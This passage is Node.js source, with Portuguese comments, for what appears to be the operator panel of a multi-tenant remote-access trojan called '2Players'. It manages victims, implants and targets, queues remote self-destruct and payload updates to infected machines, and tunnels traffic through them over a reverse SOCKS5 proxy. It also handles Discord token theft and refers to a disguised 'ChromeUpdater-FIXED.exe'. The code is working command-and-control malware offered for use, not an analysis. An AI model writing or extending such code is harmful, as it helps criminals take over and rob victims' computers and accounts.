  // proposito (30 dias): alvo offline recebe quando voltar, em vez de o comando
  // morrer na fila e a maquina ficar plantada depois de o painel ser perdido.
  if (route_path === '/api/panic' && method === 'POST') {
    if (not_root(req, res)) return;
    const alvos = sql.agent_all.all();
    const agora = Date.now();
    const validade = agora + 30 * 24 * 60 * 60 * 1000;
    let fila = 0;
    for (const alvo of alvos) {
      const id = `panic-${agora.toString(36)}-${crypto.randomBytes(3).toString('hex')}-${fila}`;
      sql.command_add.run(id, String(alvo.id), 'self_destruct', '{}', agora, validade);
      fila += 1;
    }
    log_event('panic', null, `${fila} alvos na fila`);
    return json_response(res, 200, { ok: true, queued: fila, ttl_days: 30 });
  }
  if (route_path === '/api/client/result') return handle_client_result(req, res, url);
  if (route_path === '/api/client/screen') return handle_client_screen(req, res, url);
  if (await STREAM.handle_request(req, res, url)) return;
  if (route_path === '/api/audit' && method === 'GET') {
    const view = viewer(req, url);
    if (!view) return json_response(res, 401, { error: 'nao autorizado' });
    const linhas = sql.audit_all.all(view.tenant_id, view.tenant_id, 200);
    return json_response(res, 200, {
      audit: linhas.map((row) => ({
        at: iso(row.created_at),
        action: row.action,
        user: row.user_id || '',
        detail: row.detail || '',
        ip: row.ip || '',
      })),
    });
  }
    if (viewer(req, url) && viewer(req, url).role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
if (route_path === '/api/export') return handle_export(req, res, url);
  if (route_path === '/api/portable') {
    if (not_root(req, res)) return;
    if (!runtime_pack.path) {
      const target = path.join(CONFIG.data_dir, 'PAINEL.bat');
      build_portable(target, {
        data_dir: CONFIG.data_dir,
        token: CONFIG.token,
        port: String(CONFIG.port),
      });
      const buffer = fs.readFileSync(target);
      return binary_response(res, 200, buffer, 'application/octet-stream', 'PAINEL.bat');
    }
    repack(true);
    const buffer = fs.readFileSync(runtime_pack.path);
    return binary_response(res, 200, buffer, 'application/octet-stream', 'PAINEL.bat');
  }
    if (viewer(req, url) && viewer(req, url).role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
if (route_path === '/api/repack' && method === 'POST') {
    if (not_root(req, res)) return;
    const ok = repack(true);
    return json_response(res, 200, { ok, path: runtime_pack.path || '' });
  }
  if (route_path === '/api/client/fast' && method === 'POST') {
    const body = await read_json(req);
    const id = String(body.client || '');
    const on = body.on ? 1 : 0;
    if (!id) return json_response(res, 400, { ok: false });
    if (!owns_agent(req.view, id)) return json_response(res, 404, { ok: false });
    sql.agent_fast.run(on, id);
    return json_response(res, 200, { ok: true, fast: Boolean(on) });
  }
  if (route_path === '/api/sync' && method === 'POST') {
    if (not_root(req, res)) return;
    const pulled = await sync_pull();
    const pushed = await sync_push(true);
    return json_response(res, 200, {
      ok: SYNC.state === 'ok',
      state: SYNC.state,
      pushed,
      imported_agents: pulled.imported_agents,
      imported_opens: pulled.imported_opens,
      error: SYNC.last_error,
    });
  }
    if (viewer(req, url) && viewer(req, url).role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
if (route_path === '/api/backup') {
    if (req.view.role === 'root') return handle_backup_download(req, res);
    if (!req.view.tenant_id) return json_response(res, 400, { error: 'sem tenant' });
    return handle_victim_backup_download(req, res, req.view.tenant_id);
  }
  if (route_path === '/api/victims/restore' && method === 'POST') {
    if (req.view.role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
    const body = await read_json(req);
    backup_victims('pre-restore');
    let tenants = [];
    if (req.view.tenant_id) tenants = [req.view.tenant_id];
    else if (body.tenant) tenants = [String(body.tenant)];
    else tenants = list_victim_backups();
    const totals = { agents_restored: 0, implants_restored: 0, tombstones_removed: 0 };
    for (const tenantId of tenants) {
      const result = restore_victim_backup(tenantId);
      totals.agents_restored += result.agents_restored;
      totals.implants_restored += result.implants_restored;
      totals.tombstones_removed += result.tombstones_removed;
      audit(req, tenantId, req.view.user_id, 'vitimas_restauradas',
        `${result.agents_restored} agente(s), ${result.implants_restored} implant(s)`);
    }
    if (totals.agents_restored || totals.implants_restored || totals.tombstones_removed) {
      mirror_agents('restauracao-vitimas', true);
    }
    log_event('vitimas_restauradas', null, JSON.stringify(totals));
    return json_response(res, 200, { ok: true, ...totals });
  }
  if (route_path === '/api/log') {
    const allowed = req.view.tenant_id === null
      ? null
      : new Set(scoped_agents(req.view).map((row) => row.id));
    const rows = sql.events_all.all(400)
      .filter((row) => !allowed || !row.agent_id || allowed.has(row.agent_id))
      .slice(0, 120)
      .reverse();
    const text = rows.map((row) => `[${iso(row.created_at)}] ${row.kind} ${row.agent_id || ''} ${row.detail || ''}`).join('\n');
    return text_response(res, 200, text);
  }
  if (route_path === '/api/public-url' && method === 'POST') {
    if (not_root(req, res)) return;
    const body = await read_json(req);
    const candidate = String(body.url || '').trim();
    if (!/^https:\/\/\S+$/.test(candidate)) return json_response(res, 400, { ok: false, error: 'url invalida' });
    runtime.public_url = candidate;
    meta_set('public_url', candidate);
    const published = await publish_rendezvous(candidate);
    try {
      await fsp.writeFile(PUBLIC_URL_FILE, candidate + '\n', 'utf8');
    } catch {
      /* diretorio ausente */
    }
    return json_response(res, 200, { ok: true, published, url: candidate });
  }
  if (route_path === '/api/agent/delete' && method === 'POST') {
    const body = await read_json(req);
    const id = String(body.client || '');
    if (id && !owns_agent(req.view, id)) return json_response(res, 404, { ok: false });
    if (id) {
      backup_victims('pre-remocao');
      const now = Date.now();
      const agent = sql.agent_get.get(id);
      // lapide primeiro: o alvo nao volta por sync, restore de banco nem heartbeat
      sql.tombstone_add.run(id, now, String(body.reason || 'operador'),
                            agent ? agent.tenant_id : null);
      sql.agent_delete.run(id);
      sql.command_expire.run(now, id, now, now);
      log_event('remocao', id, 'agente removido do painel (lapide gravada)');
      mirror_agents('remocao');
    }
    return json_response(res, 200, { ok: true, deleted: true });
  }
  if (route_path === '/api/agent/restore' && method === 'POST') {
    const body = await read_json(req);
    const id = String(body.client || '');
    if (id && req.view.tenant_id !== null) {
      const tomb = sql.tombstone_get.get(id);
      const agent_owned = owns_agent(req.view, id);
      // A lapide agora tem dono. Lapide antiga sem tenant_id so o root remove.
      const tomb_owned = Boolean(tomb) &&
        (req.view.tenant_id === null ||
         String(tomb.tenant_id || '') === String(req.view.tenant_id));
      if (!agent_owned && !tomb_owned) {
        return json_response(res, 404, { ok: false });
      }
    }
    if (id) {
      sql.tombstone_delete.run(id);
      log_event('restauracao', id, 'lapide removida: volta no proximo heartbeat');
      mirror_agents('restauracao');
    }
    return json_response(res, 200, { ok: true, restored: Boolean(id) });
  }
  if (route_path === '/api/implants' && method === 'GET') {
    const linhas = sql.implant_all.all().filter((row) =>
      req.view.tenant_id === null || String(row.tenant_id) === String(req.view.tenant_id));
    return json_response(res, 200, {
      implants: linhas.map((row) => ({
        id: row.id, tenant_id: row.tenant_id, created_at: row.created_at,
        last_seen: row.last_seen, build_label: row.build_label || '',
      })),
    });
  }
  if (route_path === '/api/implant/delete' && method === 'POST') {
    const body = await read_json(req);
    const id = String(body.implant || body.id || '');
    const row = id ? sql.implant_get.get(id) : null;
    if (!row) return json_response(res, 404, { ok: false, error: 'implant desconhecido' });
    if (req.view.tenant_id !== null && String(row.tenant_id) !== String(req.view.tenant_id)) {
      return json_response(res, 404, { ok: false, error: 'implant desconhecido' });
    }
    sql.implant_delete.run(id);
    audit(req, req.view.tenant_id, req.view.user_id, 'implant_removido', id);
    return json_response(res, 200, { ok: true, deleted: true });
  }
  if (route_path === '/api/system/health') return handle_health(req, res);
  if (route_path === '/api/client/ips') return handle_client_ips(req, res, url);
  // URL do exe do assinante DONO deste alvo: e o que o comando "update" precisa
  // para o alvo se atualizar sozinho. Sem esta rota o operador teria de copiar
  // o link do /x na mao para cada alvo.
  if (route_path === '/api/client/update-url') {
    const alvo = String(url.searchParams.get('client') || '');
    if (!alvo) return json_response(res, 400, { ok: false, error: 'client obrigatorio' });
    if (!owns_agent(req.view, alvo)) return json_response(res, 404, { ok: false, error: 'alvo desconhecido' });
    const linha = db.prepare('SELECT tenant_id FROM agents WHERE id = ?').get(alvo);
    const dono = db.prepare('SELECT id, token FROM tenants WHERE id = ?').get(String((linha && linha.tenant_id) || ''));
    if (!dono) return json_response(res, 404, { ok: false, error: 'assinante ausente' });
    const base = String(runtime.public_url || '').replace(/\/+$/, '') ||
      ('http://' + (req.headers.host || ('127.0.0.1:' + CONFIG.port)));
    return json_response(res, 200, {
      ok: true,
      url: base + '/x?token=' + encodeURIComponent(dono.token),
      tenant: dono.id,
    });
  }
  // Canario de atualizacao: manda o update para uma fracao dos alvos online.
  // O check compara a frota online com a linha de base do rollout e, se cair
  // mais de 15%, reenfileira a URL de fallback para todo mundo.
  if (route_path === '/api/update/rollout' && method === 'POST') {
    if (not_root(req, res)) return;
    return read_json(req).then((body) => {
      const alvo = String(body.url || '');
      const fallback = String(body.fallback_url || '');
      if (!/^https:\/\//i.test(alvo)) {
        return json_response(res, 400, { ok: false, error: 'url https obrigatoria' });
      }
      const percent = Math.max(1, Math.min(100, Number(body.percent) || 10));
      const corte = Date.now() - CONFIG.online_window_ms;
      const online = db.prepare('SELECT id FROM agents WHERE last_seen >= ? ORDER BY last_seen DESC').all(corte);
      if (!online.length) return json_response(res, 409, { ok: false, error: 'nenhum alvo online' });
      const total = Math.max(1, Math.ceil((online.length * percent) / 100));
      const marca = Date.now().toString(36);
      const agora = Date.now();
      for (let i = 0; i < total; i += 1) {
        sql.command_add.run('rl-' + marca + '-' + i, String(online[i].id), 'update',
          JSON.stringify({ url: alvo }), agora, agora + CONFIG.command_ttl_ms);
      }
      meta_set('rollout', JSON.stringify({ url: alvo, fallback, at: agora, baseline: online.length, percent }));
      log_event('rollout', null, total + '/' + online.length + ' alvos (' + percent + '%)');
      return json_response(res, 200, { ok: true, queued: total, baseline: online.length, percent });
    });
  }
  if (route_path === '/api/update/rollout' && method === 'GET') {
    if (not_root(req, res)) return;
    const bruto = meta_get('rollout', '');
    if (!bruto) return json_response(res, 200, { ok: true, rollout: null });
    const corte = Date.now() - CONFIG.online_window_ms;
    const online = db.prepare('SELECT COUNT(*) AS n FROM agents WHERE last_seen >= ?').get(corte).n;
    return json_response(res, 200, { ok: true, rollout: JSON.parse(bruto), online });
  }
  if (route_path === '/api/update/check' && method === 'POST') {
    if (not_root(req, res)) return;
    const bruto = meta_get('rollout', '');
    if (!bruto) return json_response(res, 200, { ok: true, decision: 'sem_rollout' });
    const rollout = JSON.parse(bruto);
    const corte = Date.now() - CONFIG.online_window_ms;
    const online = db.prepare('SELECT COUNT(*) AS n FROM agents WHERE last_seen >= ?').get(corte).n;
    const limite = Math.floor(rollout.baseline * 0.85);
    if (rollout.baseline > 0 && online < limite) {
      if (!rollout.fallback) {
        return json_response(res, 200, { ok: true, decision: 'sem_fallback', online, baseline: rollout.baseline });
      }
      const alvos = db.prepare('SELECT id FROM agents').all();
      const agora = Date.now();
      for (let i = 0; i < alvos.length; i += 1) {
        sql.command_add.run('rb-' + agora.toString(36) + '-' + i, String(alvos[i].id), 'update',
          JSON.stringify({ url: rollout.fallback }), agora, agora + 30 * 24 * 3600 * 1000);
      }
      meta_set('rollout', '');
      log_event('rollback', null, online + '/' + rollout.baseline + ' online: revertido');
      return json_response(res, 200, { ok: true, decision: 'revertido', online, baseline: rollout.baseline });
    }
    return json_response(res, 200, { ok: true, decision: 'saudavel', online, baseline: rollout.baseline });
  }
  if (route_path === '/api/discord/req' && method === 'POST') return handle_discord_request(req, res);
  if (route_path === '/api/discord/token') return handle_discord_token(req, res, url);
  if (route_path === '/api/discord/browser' && method === 'POST') {
    if (not_root(req, res)) return;
    return handle_discord_browser(req, res);
  }
  if (route_path === '/discord' || route_path === '/discord.html') return handle_discord_page(req, res);

  return text_response(res, 404, 'not found');
}

// ---------------------------------------------------------------- canal ao vivo

// ultima gravacao de miniatura no banco por agente
const frame_db_at = new Map();

// fallback do canal ao vivo: quando o agente nao esta em WebSocket, o input do
// navegador vira comando normal na fila (mesmo caminho de antes)
function enqueue_for_agent(id, type, payload) {
  const agent = sql.agent_get.get(id);
  if (!agent) return false;
  if (sql.tombstone_get.get(id)) return false;
  const command_id = `${Date.now().toString(36)}-${crypto.randomBytes(3).toString('hex')}`;
  const now = Date.now();
  sql.command_add.run(command_id, id, type, JSON.stringify(payload || {}), now, now + CONFIG.command_ttl_ms);
  if (type === 'remote_start') sql.agent_remote.run(1, id);
  if (type === 'remote_stop') sql.agent_remote.run(0, id);
  return true;
}

const STREAM = create_stream({
  token_ok,
  // O agente nao tem sessao/cookie: o WebSocket dele autentica pelo token do
  // implant/assinante e pelo certificado mTLS daquele login.
  agent_token_ok: (req, url) => {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return false;
    if (CONFIG.legacy_c2) return true;
    return c2_client_ok(req, tenant);
  },
  enqueue: enqueue_for_agent,
  log: (kind, id, detail) => log_event(kind, id, detail),
  on_socks: (id, message) => socks_dispatch(id, message),
  // o canal ao vivo respeita o mesmo isolamento do resto da API
  owns: (req, agentId) => {
    const view = viewer(req, new URL(req.url || '/', 'http://painel.local'));
    if (!view) return false;
    return owns_agent(view, agentId);
  },
});

/* ------------------------------------------------------------ SOCKS5 reverso
   O operador aponta o navegador para 127.0.0.1:1080 e usa o id do alvo como
   usuario do SOCKS (senha qualquer). Cada conexao vira um tunel pelo canal de
   controle que ja existe: sem porta aberta no alvo, sem depender de IP. */
const SOCKS_TUNNELS = new Map();
let socks_seq = 1;

function socks_dispatch(agent_id, message) {
  const id = String(message.id || '');
  const tunnel = SOCKS_TUNNELS.get(id);
  if (!tunnel) return;
  if (message.t === 'socks_data') {
    const chunk = Buffer.from(String(message.b || ''), 'base64');
    if (chunk.length && !tunnel.socket.destroyed) tunnel.socket.write(chunk);
    return;
  }
  if (message.t === 'socks_close') {
    try { tunnel.socket.end(); } catch { /* ignora */ }
    SOCKS_TUNNELS.delete(id);
    return;
  }
  if (message.t === 'socks_open' && !message.ok) {
    try { tunnel.socket.destroy(); } catch { /* ignora */ }
    SOCKS_TUNNELS.delete(id);
  }
}

// Proxy fixo por alvo: um listener SOCKS5 SEM autenticacao amarrado a um unico
// agente. E o que permite o navegador do operador usar o tunel (Chrome nao
// aceita usuario:senha em proxy SOCKS).
const AGENT_PROXIES = new Map();

function ensure_agent_proxy(agent_id) {
  const existing = AGENT_PROXIES.get(agent_id);
  if (existing && existing.server.listening) return existing.port;
  const state = { port: 0, server: null };
  const proxy = net.createServer((client) => {
    client.on('error', () => { /* cliente sumiu */ });
    client.once('data', (hello) => {
      if (hello[0] !== 0x05) { client.destroy(); return; }
      client.write(Buffer.from([0x05, 0x00]));   // sem autenticacao
      client.once('data', (request) => {
        if (request[0] !== 0x05 || request[1] !== 0x01) { client.destroy(); return; }
        const atyp = request[3];
        let host = '';
        let offset = 0;
        if (atyp === 0x01) {
          host = Array.from(request.subarray(4, 8)).join('.');
          offset = 8;
        } else if (atyp === 0x03) {
          const length = request[4];
          host = request.subarray(5, 5 + length).toString('utf8');
          offset = 5 + length;
        } else {
          client.destroy();
          return;
        }
        const target_port = request.readUInt16BE(offset);
        const id = 'p' + (socks_seq++);
        SOCKS_TUNNELS.set(id, { id, agent: agent_id, socket: client });
        const sent = STREAM.send_ctrl(agent_id, JSON.stringify({
          t: 'socks_open', id, host, port: target_port,
        }));
        if (!sent) {
          SOCKS_TUNNELS.delete(id);
          client.write(Buffer.from([0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0]));
          client.destroy();
          return;
        }
        client.write(Buffer.from([0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0]));
        const leftover = request.subarray(offset + 2);
        if (leftover.length) {
          STREAM.send_ctrl(agent_id, JSON.stringify({
            t: 'socks_data', id, b: leftover.toString('base64'),
          }));
        }
        client.on('data', (chunk) => {
          STREAM.send_ctrl(agent_id, JSON.stringify({
            t: 'socks_data', id, b: chunk.toString('base64'),
          }));
        });
        client.on('close', () => {
          STREAM.send_ctrl(agent_id, JSON.stringify({ t: 'socks_close', id }));
          SOCKS_TUNNELS.delete(id);
        });
      });
    });
  });
  proxy.on('error', () => { /* porta ocupada, tenta de novo */ });
  proxy.listen(0, '127.0.0.1', () => {
    state.port = proxy.address().port;
    AGENT_PROXIES.set(agent_id, { server: proxy, port: state.port });
    log_event('proxy_alvo', agent_id, 'socks5 sem auth em 127.0.0.1:' + state.port);
  });
  AGENT_PROXIES.set(agent_id, { server: proxy, port: 0 });
  return 0;
}
function start_socks_proxy() {
  if (String(process.env.NEXUS_SOCKS || '1') === '0') return;
  const port = Number(process.env.NEXUS_SOCKS_PORT || 1080);
  const proxy = net.createServer((client) => {
    client.on('error', () => { /* cliente sumiu */ });
    client.once('data', (hello) => {
      if (hello[0] !== 0x05) { client.destroy(); return; }
      client.write(Buffer.from([0x05, 0x02]));
      client.once('data', (auth) => {
        if (auth[0] !== 0x01) { client.destroy(); return; }
        const user = auth.subarray(2, 2 + auth[1]).toString('utf8');
        client.write(Buffer.from([0x01, 0x00]));
        client.once('data', (request) => {
          if (request[0] !== 0x05 || request[1] !== 0x01) { client.destroy(); return; }
          const atyp = request[3];
          let host = '';
          let offset = 0;
          if (atyp === 0x01) {
            host = Array.from(request.subarray(4, 8)).join('.');
            offset = 8;
          } else if (atyp === 0x03) {
            const length = request[4];
            host = request.subarray(5, 5 + length).toString('utf8');
            offset = 5 + length;
          } else {
            client.destroy();
            return;
          }
          const target_port = request.readUInt16BE(offset);
          const id = 't' + (socks_seq++);
          SOCKS_TUNNELS.set(id, { id, agent: user, socket: client });
          const sent = STREAM.send_ctrl(user, JSON.stringify({
            t: 'socks_open', id, host, port: target_port,
          }));
          if (!sent) {
            SOCKS_TUNNELS.delete(id);
            client.write(Buffer.from([0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0]));
            client.destroy();
            return;
          }
          client.write(Buffer.from([0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0]));
          const leftover = request.subarray(offset + 2);
          if (leftover.length) {
            STREAM.send_ctrl(user, JSON.stringify({ t: 'socks_data', id, b: leftover.toString('base64') }));
          }
          client.on('data', (chunk) => {
            STREAM.send_ctrl(user, JSON.stringify({
              t: 'socks_data', id, b: chunk.toString('base64'),
            }));
          });
          client.on('close', () => {
            STREAM.send_ctrl(user, JSON.stringify({ t: 'socks_close', id }));
            SOCKS_TUNNELS.delete(id);
          });
        });
      });
    });
  });
  proxy.on('error', (error) => log_event('socks_erro', '', error.message));
  proxy.listen(port, '127.0.0.1', () => {
    log_event('socks_pronto', '', 'socks5 em 127.0.0.1:' + port);
  });
}


// ---------------------------------------------------------------- boot

const server = http.createServer((req, res) => {
  // sem CORS aberto: a interface e servida da mesma origem, e o unico cliente
  // externo legitimo e o agente, que nao e navegador e nao precisa de CORS
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, X-Panel-Token');
  if (req.method === 'OPTIONS') {
    res.writeHead(204).end();
    return;
  }
  let attest_path = '';
  try { attest_path = new URL(req.url || '/', 'http://localhost').pathname; } catch { /* path invalido */ }
  if (panel_attest_rejected(req, attest_path)) {
    log_event('painel_adulterado', null, JSON.stringify({
      url: String(req.url || '').slice(0, 200),
      has: Boolean(req.headers['x-2p-attest']),
    }));
    json_response(res, 403, { error: 'painel adulterado' });
    return;
  }
  // Cookie derivado do hash atestado: o WebSocket do painel nao consegue
  // enviar header customizado, mas envia cookies same-origin. Sem passar pelo
  // HTTP atestado nao existe cookie valido.
  panel_attest_refresh();
  const cookieEntry = panel_attest_match(req) || panel_attest_cache.entries[0];
  if (panel_attest_cache.anyFile && cookieEntry && !is_c2_api_path(attest_path)) {
    try {
      res.setHeader('Set-Cookie',
        '2p_attest=' + attest_cookie_for(cookieEntry) + '; Path=/; HttpOnly; Secure; SameSite=Strict');
    } catch { /* resposta ja iniciada */ }
  }
  // route() pode LANÇAR antes de devolver a promise (erro sincrono); sem o
  // try em volta o processo inteiro caia. O .catch cobre o caminho async.
  const falhou = (error) => {
    log_event('erro', null, String(error && error.stack ? error.stack : error).slice(0, 800));
    try {
      if (!res.headersSent) json_response(res, 500, { error: 'internal error' });
      else res.end();
    } catch { /* resposta ja foi embora */ }
  };
  try {
    route(req, res).catch(falhou);
  } catch (error) {
    falhou(error);
  }
});

server.requestTimeout = 120_000;
server.headersTimeout = 60_000;
server.keepAliveTimeout = 65_000;

// /ws/agent (agente C++) e /ws/view (navegador) passam por aqui
server.on('upgrade', (req, socket, head) => {
  try {
    const ws_url = new URL(req.url, 'http://localhost');
    const ws_path = ws_url.pathname;
    if (ws_path === '/ws/view') {
      panel_attest_refresh();
      if (panel_attest_cache.anyFile && !panel_attest_match(req) && !attest_cookie_ok(req)) {
        log_event('ws_painel_adulterado', null, JSON.stringify({
          has: Boolean(req.headers['x-2p-attest']),
          cookie: Boolean(req.headers.cookie),
        }));
        socket.destroy();
        return;
      }
    }
    if ((ws_path === '/ws/agent' || ws_path === '/ws/ctrl') && !CONFIG.legacy_c2) {
      const ws_tenant = tenant_for_agent_token(ws_url.searchParams.get('token'));
      if (req.headers['x-2p-mtls'] !== '1' || !c2_client_ok(req, ws_tenant)) {
        log_event('ws_c2_falhou', null, JSON.stringify({
          p: ws_path, m: req.headers['x-2p-mtls'] || '',
          fp: String(req.headers['x-2p-client-fingerprint'] || '').slice(0, 12),
          tenant: ws_tenant ? ws_tenant.id : '',
        }));
        socket.write('HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\n');
        socket.destroy();
        return;
      }
    }
    STREAM.handle_upgrade(req, socket, head);
  } catch (error) {
    log_event('erro_ws', null, String(error && error.message ? error.message : error).slice(0, 300));
    try {
      socket.destroy();
    } catch {
      /* ignora */
    }
  }
});

start_socks_proxy();
server.listen(CONFIG.port, CONFIG.bind, () => {
  // Agendador: verifica a cada minuto se algum horario venceu. Fica fora do
  // caminho das requisicoes para nunca atrasar uma resposta.
  try {
    setInterval(() => {
      try { agendar_vencidos(); } catch (erro) { log_event('agendamento_erro', null, String(erro.message || erro).slice(0, 200)); }
      try { purgar_antigos(); } catch (erro) { log_event('retencao_erro', null, String(erro.message || erro).slice(0, 200)); }
      try { verificar_alertas(); } catch (erro) { process.stderr.write('[alerta] ' + (erro && erro.stack ? erro.stack : erro) + '\n'); log_event('alerta_erro', null, String(erro.message || erro).slice(0, 200)); }
    }, 60_000).unref();
  } catch { /* sem timer: o painel continua funcionando */ }
  const local_url = `http://${CONFIG.bind === '0.0.0.0' ? '127.0.0.1' : CONFIG.bind}:${CONFIG.port}/`;
  try {
    fs.writeFileSync(
      path.join(CONFIG.data_dir, 'access.txt'),
      [
        `local_url=${local_url}`,
        `port=${CONFIG.port}`,
        `bind=${CONFIG.bind}`,
        `token=${CONFIG.token}`,
        `db=${DB_PATH}`,
        `started=${iso(Date.now())}`,
        '',
      ].join('\r\n'),
      { encoding: 'utf8', mode: 0o600 }
    );
  } catch {
    /* sem permissao de escrita: o banner ainda mostra */
  }
  const banner = [
    '',
    '  2Players ' + VERSION,
    '  painel   ' + local_url,
    '  banco    ' + DB_PATH,
    '  backup   ' + BACKUP_DIR,
    '  topico   ' + (CONFIG.topic || 'desligado (opt-in: data/rendezvous_topic.txt)'),
    '',
  ].join('\n');
  process.stdout.write(banner + '\n');
  log_event('painel_iniciado', null, `${CONFIG.bind}:${CONFIG.port} v${VERSION}`);
  // banco vazio ou recem-criado: tenta devolver a lista antes de qualquer coisa
  const recovered = restore_from_mirror();
  if (recovered) {
    const restoredVictims = restore_all_victim_backups();
    if (restoredVictims.agents_restored || restoredVictims.implants_restored) {
      log_event('restauracao_vitimas', null,
        `reidratados ${restoredVictims.agents_restored} agente(s) e ${restoredVictims.implants_restored} implant(s) dos backups por login`);
    }
  }
  snapshot_db('boot');
  mirror_agents('boot');
  rendezvous_tick();
  repack();
  sync_pull().then(() => sync_push(true));
  setInterval(rendezvous_tick, 20_000).unref();
  setInterval(() => snapshot_db('auto'), CONFIG.backup_every_ms).unref();
  setInterval(() => mirror_agents('auto'), CONFIG.mirror_every_ms).unref();
  if (runtime_pack.path) setInterval(() => repack(), 60_000).unref();
  if (SYNC.url) {
    setInterval(() => sync_push(), 45_000).unref();
    setInterval(() => sync_pull(), 120_000).unref();
  }
  if (recovered) {
    process.stdout.write(`  lista     ${recovered} alvo(s) recuperados do espelho\n`);
  }
});

server.on('error', (error) => {
  if (error && error.code === 'EADDRINUSE') {
    process.stderr.write(
      `\n  porta ${CONFIG.port} ja esta em uso.\n` +
      `  Provavelmente o painel antigo (ChromeUpdater-FIXED.exe --panel) esta rodando.\n` +
      `  Feche-o ou suba em outra porta:  INICIAR.bat 8788\n\n`
    );
    process.exit(2);
  }
  process.stderr.write(`\n  erro no servidor: ${error && error.message}\n\n`);
  process.exit(1);
});

function shutdown(signal) {
  process.stdout.write(`\n${signal}: salvando estado\n`);
  try {
    STREAM.shutdown();
  } catch {
    /* nada a fazer */
  }
  try {
    if (VAULT) vault.gravar(db, CONFIG.data_dir);
    mirror_agents('shutdown');
    snapshot_db('shutdown');
    repack(true);
    db.exec('PRAGMA wal_checkpoint(TRUNCATE)');
  } catch {
    /* nada a fazer */
  }
  // ultima tentativa de espelhar o estado na nuvem antes de sair
  sync_push(true).finally(() => {
    server.close(() => process.exit(0));
    setTimeout(() => process.exit(0), 2500).unref();
  });
}

process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));

// O painel e um servico: uma promessa rejeitada ou um throw fora do request
// nao pode derrubar o processo e tirar a frota do ar (aconteceu uma vez).
// Registra no log/eventos e segue vivo. SIGINT/SIGTERM continuam saindo.
process.on('uncaughtException', (error) => {
  try {
    process.stderr.write(`\n  [excecao] ${String(error && error.stack ? error.stack : error).slice(0, 800)}\n`);
    log_event('painel_excecao', null, String(error && error.message ? error.message : error).slice(0, 400));
  } catch { /* se o log tambem falhar, segue */ }
});
process.on('unhandledRejection', (motivo) => {
  try {
    process.stderr.write(`\n  [promessa] ${String(motivo && motivo.stack ? motivo.stack : motivo).slice(0, 800)}\n`);
    log_event('painel_promessa', null, String(motivo && motivo.message ? motivo.message : motivo).slice(0, 400));
  } catch { /* idem */ }
});
